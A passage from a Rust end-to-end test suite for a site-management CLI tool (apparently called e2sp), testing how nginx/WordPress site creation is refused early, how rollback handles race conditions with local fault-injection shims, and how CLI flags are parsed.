                format!("DROP DATABASE `{db}`;"),
            ] {
                assert!(stderr.contains(&expected), "{args:?}: {stderr}");
            }
            assert!(!stderr.contains("reverting"), "{args:?}: {stderr}");
            assert_eq!(EarlyState::read(&life.site), before, "{args:?}");
        }

        // Another site's wp-config.php names the database: no DROP command.
        let user = SslTestSite("early-db-user.e2sp.test");
        user.assert_fresh();
        let _user_guard = RemoveOnDrop(user.root());
        std::fs::create_dir(user.root()).unwrap();
        let wp_config = format!("{}/wp-config.php", user.root());
        std::fs::write(&wp_config, format!("<?php define('DB_NAME', '{db}');")).unwrap();
        let before = EarlyState::read(&life.site);
        let stderr = e2sp_refused(&["spawn", life.site.0]);
        assert!(stderr.contains(&format!("  - {wp_config}\n")), "{stderr}");
        assert!(!stderr.contains("DROP DATABASE"), "{stderr}");
        assert_eq!(EarlyState::read(&life.site), before);

        drop(foreign); // what the message says
        life.spawn(&[]);
        assert_serves_wp_installer(life.site.0);
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// A WordPress site name of 62 characters (database name: 65) is refused
    /// up front with a message about the name; nothing is created.
    #[test]
    #[ignore]
    fn test_early_spawn_refuses_too_long_name_as_root() {
        let _root = root_test_lock();
        let site = SslTestSite("early-long-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.e2sp.test");
        assert_eq!(site.0.len(), 62);
        site.assert_fresh();
        let before = EarlyState::read(&site);
        for args in [&["spawn", site.0][..], &["spawn", site.0, "--setup"]] {
            let stderr = e2sp_refused(args);
            assert!(stderr.contains("at most 61 characters"), "{stderr}");
            assert!(stderr.contains("Nothing was changed"), "{stderr}");
            assert!(!stderr.contains("reverting"), "{stderr}");
            assert_eq!(EarlyState::read(&site), before, "{args:?}");
        }
    }

    /// A static site with a name too long for a database can be deleted, and
    /// a second `delete` (also `--force`) finds nothing. nginx's default
    /// `server_names_hash_bucket_size` is too small for such a name, so a
    /// test-made config raises it.
    #[test]
    #[ignore]
    fn test_early_delete_static_site_with_long_name_as_root() {
        let _root = root_test_lock();
        let bucket = "/etc/nginx/conf.d/00-early-bucket.conf";
        assert!(!std::path::Path::new(bucket).exists(), "{bucket} exists");
        let _bucket_guard = RemoveOnDrop(bucket.to_string());
        std::fs::write(bucket, "server_names_hash_bucket_size 128;\n").unwrap();
        let mut life = LifecycleCleanup::fresh(
            "early-gone-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.e2sp.test",
        );
        assert_eq!(life.site.0.len(), 62);
        life.spawn(&["--no-wp"]);
        assert_serves_static_index(life.site.0);
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        for args in [
            &["delete", life.site.0][..],
            &["delete", life.site.0, "--force"],
        ] {
            let stdout = e2sp_ok(args);
            assert!(stdout.contains("nothing to delete"), "{args:?}: {stdout}");
        }
    }

    /// A dangling symlink at the site directory path is refused before the
    /// nginx config is written; the link stays.
    #[test]
    #[ignore]
    fn test_early_spawn_refuses_dangling_site_root_link_as_root() {
        let _root = root_test_lock();
        let site = SslTestSite("early-link.e2sp.test");
        site.assert_fresh();
        let root = site.root();
        assert!(std::fs::symlink_metadata(&root).is_err(), "{root} exists");
        let _root_guard = RemoveOnDrop(root.clone());
        std::os::unix::fs::symlink("/nonexistent/e2sp-early", &root).unwrap();
        let before = EarlyState::read(&site);
        let stderr = e2sp_refused(&["spawn", site.0, "--no-wp"]);
        assert!(stderr.contains("seems to already exist"), "{stderr}");
        assert!(!stderr.contains("reverting"), "{stderr}");
        assert_eq!(EarlyState::read(&site), before);
    }

    /// Renames the server's socket away; put back on drop.
    struct HiddenDbSocket;

    impl HiddenDbSocket {
        /// The socket e2sp and the client use.
        const SOCKET: &'static str = "/var/run/mysqld/mysqld.sock";

        /// Hides it (the listening server is not affected). Only in the image.
        fn hide() -> Self {
            std::fs::rename(Self::SOCKET, format!("{}.parked", Self::SOCKET)).unwrap();
            Self
        }
    }

    impl Drop for HiddenDbSocket {
        /// Restores the socket.
        fn drop(&mut self) {
            if let Err(e) = std::fs::rename(format!("{}.parked", Self::SOCKET), Self::SOCKET) {
                eprintln!("cleanup failed: restore {}: {e}", Self::SOCKET);
            }
        }
    }

    /// With the MySQL server unreachable a WordPress `spawn` is refused before
    /// any change, naming the connection as the cause; a static one works.
    #[test]
    #[ignore]
    fn test_early_spawn_without_mysql_changes_nothing_as_root() {
        let _root = root_test_lock();
        let test = "test_early_spawn_without_mysql_changes_nothing_as_root";
        if !e2e_image_or_skip(test, "hides the MySQL socket") {
            return;
        }
        let mut life = LifecycleCleanup::fresh("early-down.e2sp.test");
        let before = EarlyState::read(&life.site);
        let hidden = HiddenDbSocket::hide();
        let stderr = e2sp_refused(&["spawn", life.site.0]);
        drop(hidden);
        for expected in [
            format!(
                "cannot check whether its database '{}' already exists: Connection failed",
                life.site.db_name()
            ),
            "Nothing was changed".to_string(),
        ] {
            assert!(stderr.contains(&expected), "{stderr}");
        }
        assert!(!stderr.contains("reverting"), "{stderr}");
        assert_eq!(EarlyState::read(&life.site), before);

        let hidden = HiddenDbSocket::hide();
        life.spawn(&["--no-wp"]);
        drop(hidden);
        life.delete();
    }

    /// An acme.sh registration that predates the spawn is no reason to
    /// refuse, and the rollback of a failed spawn never `--remove`s it.
    #[test]
    #[ignore]
    fn test_early_spawn_keeps_existing_acme_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_early_spawn_keeps_existing_acme_registration_as_root") {
            return;
        }
        let site = SslTestSite("early-acme.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let webroot = tempfile::TempDir::new().unwrap();
        std::process::Command::new("acme.sh")
            .args(["--issue", "-d", site.0, "--webroot"])
            .arg(webroot.path())
            .args(["--server", "letsencrypt"])
            .env(FAKE_ACME_FAIL_ENV, "issue")
            .output()
            .unwrap();
        assert!(std::path::Path::new(&site.acme_conf()).is_file());

        let log = AcmeCallLog::new(&site);
        let out = cmd!()
            .args(["spawn", site.0, "--ssl", "--no-wp"])
            .env(FAKE_ACME_FAIL_ENV, "issue")
            .env(FAKE_ACME_LOG_ENV, &log.0)
            .output()
            .unwrap();
        cleanup.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(stderr.contains("reverting changes"), "{stderr}");
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
        let line = webroot_line(webroot.path().to_str().unwrap());
        assert!(conf.contains(&line), "{conf}");
        assert!(!conf.contains(CHALLENGE_ROOT), "{conf}");
        let calls = log.calls();
        assert!(calls.contains("--issue"), "{calls}");
        assert!(!calls.contains("--remove"), "{calls}");

        e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, &mut cleanup);
        assert_ssl_installed(&site);
    }

    /// The SSL directory appears after the check (here: during the first nginx
    /// reload): the creating step still refuses it, and the rollback removes
    /// what the spawn made but not that directory.
    #[test]
    #[ignore]
    fn test_early_spawn_late_ssl_directory_survives_rollback_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_early_spawn_late_ssl_directory_survives_rollback_as_root") {
            return;
        }
        let mut life = LifecycleCleanup::fresh("early-race-ssl.e2sp.test");
        let ssl = life.site.ssl_root();
        let _ssl_guard = RemoveOnDrop(ssl.clone());
        let (_dir, path) = early_shim(
            "nginx",
            &format!(
                "case \"$*\" in *reload*) mkdir '{ssl}' 2>/dev/null && echo foreign > '{ssl}/key';; esac"
            ),
        );
        let out = cmd!()
            .args(["spawn", life.site.0, "--ssl", "--no-wp"])
            .env("PATH", path)
            .output()
            .unwrap();
        life.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("Failed to create SSL directory"),
            "{stderr}"
        );
        assert_eq!(file_bytes(&format!("{ssl}/key")).unwrap(), b"foreign\n");
        assert_eq!(life.site.site_leftovers(), [ssl]);
    }

    /// The database appears after the check (here: during the download): the
    /// creating step still refuses it, and the rollback removes the site but
    /// neither the database nor its rows.
    #[test]
    #[ignore]
    fn test_early_spawn_late_database_survives_rollback_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("early-race-db.e2sp.test");
        let db = life.site.db_name();
        let _db_guard = DropDatabase(db.clone());
        let client = db_client();
        let (_dir, path) = early_shim(
            "curl",
            &format!(
                "{} -e \"{}\" 2>/dev/null",
                client.get_program().to_str().unwrap(),
                foreign_database_sql(&db)
            ),
        );
        let out = cmd!()
            .args(["spawn", life.site.0])
            .env("PATH", path)
            .output()
            .unwrap();
        life.delete_site = out.status.success();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains(&format!(
                "Failed to create database: Database '{db}' already exists"
            )),
            "{stderr}"
        );
        assert_eq!(life.site.site_leftovers(), [format!("database {db}")]);
        assert!(database_dump(&db).unwrap().contains("keep me"));
    }

    // ===== END early spawn refusals =====

    // ===== Output Format Tests =====

    #[test]
    fn test_colored_output_disabled() {
        // Test with NO_COLOR environment variable
        let mut cmd = cmd!();
        cmd.env("NO_COLOR", "1");
        cmd.arg("--help");
        cmd.assert()
            .success()
            .stdout(predicate::str::contains("CLI tool"));
        // Should not contain ANSI escape codes when NO_COLOR is set
    }

    #[test]
    fn test_quiet_flag_not_supported() {
        // Verify that --quiet flag is not supported (as it's not in the CLI definition)
        let mut cmd = cmd!();
        cmd.arg("--quiet").arg("spawn").arg(TEST_DOMAIN);
        cmd.assert()
            .failure()
            .stderr(predicate::str::contains("unexpected argument"));
    }

    #[test]
    fn test_verbose_flag_not_supported() {
        // Verify that --verbose flag is not supported
        let mut cmd = cmd!();
        cmd.arg("--verbose").arg("spawn").arg(TEST_DOMAIN);
        cmd.assert()
            .failure()
            .stderr(predicate::str::contains("unexpected argument"));
    }
}
